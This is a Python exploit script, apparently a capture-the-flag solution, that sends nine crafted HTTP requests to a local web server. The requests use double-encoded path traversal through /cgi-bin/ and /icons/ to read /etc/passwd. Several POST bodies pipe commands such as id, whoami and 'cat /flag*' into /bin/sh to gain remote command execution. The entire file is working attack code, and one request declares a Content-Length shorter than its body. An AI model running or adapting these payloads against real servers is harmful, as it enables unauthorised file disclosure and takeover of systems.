import socket
import time

HOST = "127.0.0.1"
PORT = 32796

def send_raw(payload_bytes, label=""):
    s = socket.socket()
    s.settimeout(10)
    try:
        s.connect((HOST, PORT))
        s.send(payload_bytes)
        time.sleep(2)
        resp = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            resp += chunk
        status_line = resp.split(b"\r\n")[0].decode(errors="replace")
        body_start = resp.find(b"\r\n\r\n")
        body = resp[body_start+4:] if body_start != -1 else b""
        print(f"[{label}] Status: {status_line}")
        print(f"[{label}] Body ({len(body)}b): {body[:600].decode(errors='replace')}")
        if b"root:x:0:0" in body or b"uid=" in body:
            print(f"[{label}] *** SUCCESS ***")
        print()
    except Exception as e:
        print(f"[{label}] Error: {e}")
        print()
    finally:
        s.close()

# %%32%65 form: raw bytes .%%32%65 = . % % 3 2 % 6 5 (8 bytes)
# In Python bytes literal, % has no special meaning
traverse_4 = b".%%32%65/.%%32%65/.%%32%65/.%%32%65"  # 4 levels of ..
traverse_5 = b".%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65"  # 5 levels

# Payload 1: GET /cgi-bin/.%%32%65 x4 /etc/passwd
req = b"GET /cgi-bin/" + traverse_4 + b"/etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32796\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n"
send_raw(req, "GET cgi-bin 4lvl %%32%%65 /etc/passwd")

# Payload 2: GET /cgi-bin/.%%32%65 x5 /etc/passwd  
req = b"GET /cgi-bin/" + traverse_5 + b"/etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32796\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n"
send_raw(req, "GET cgi-bin 5lvl %%32%%65 /etc/passwd")

# Payload 3: POST /cgi-bin/.%%32%65 x4 /bin/sh
req = b"POST /cgi-bin/" + traverse_4 + b"/bin/sh HTTP/1.1\r\nHost: 127.0.0.1:32796\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 12\r\n\r\necho;id;ls /"
send_raw(req, "POST cgi-bin 4lvl %%32%%65 /bin/sh")

# Payload 4: POST /cgi-bin/.%%32%65 x5 /bin/sh
req = b"POST /cgi-bin/" + traverse_5 + b"/bin/sh HTTP/1.1\r\nHost: 127.0.0.1:32796\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 12\r\n\r\necho;id;ls /"
send_raw(req, "POST cgi-bin 5lvl %%32%%65 /bin/sh")

# Payload 5: GET /icons/.%%32%65 x4 /etc/passwd
req = b"GET /icons/" + traverse_4 + b"/etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32796\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n"
send_raw(req, "GET icons 4lvl %%32%%65 /etc/passwd")

# Payload 6: GET /icons/.%%32%65 x5 /etc/passwd
req = b"GET /icons/" + traverse_5 + b"/etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32796\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n"
send_raw(req, "GET icons 5lvl %%32%%65 /etc/passwd")

# Payload 7: GET /cgi-bin/.%%32%65 x4 /bin/sh with query params
req = b"GET /cgi-bin/" + traverse_4 + b"/bin/sh?cmd=id HTTP/1.1\r\nHost: 127.0.0.1:32796\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n"
send_raw(req, "GET cgi-bin 4lvl %%32%%65 /bin/sh?cmd=id")

# Payload 8: POST /cgi-bin/.%%32%65 x4 /bin/sh with different body
req = b"POST /cgi-bin/" + traverse_4 + b"/bin/sh HTTP/1.1\r\nHost: 127.0.0.1:32796\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 24\r\n\r\necho;whoami;cat /flag*;ls /"
send_raw(req, "POST cgi-bin 4lvl %%32%%65 /bin/sh flag")

# Payload 9: POST /cgi-bin/.%%32%65 x5 /bin/sh with flag search
req = b"POST /cgi-bin/" + traverse_5 + b"/bin/sh HTTP/1.1\r\nHost: 127.0.0.1:32796\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 24\r\n\r\necho;whoami;cat /flag*;ls /"
send_raw(req, "POST cgi-bin 5lvl %%32%%65 /bin/sh flag")

print("[*] All payloads sent")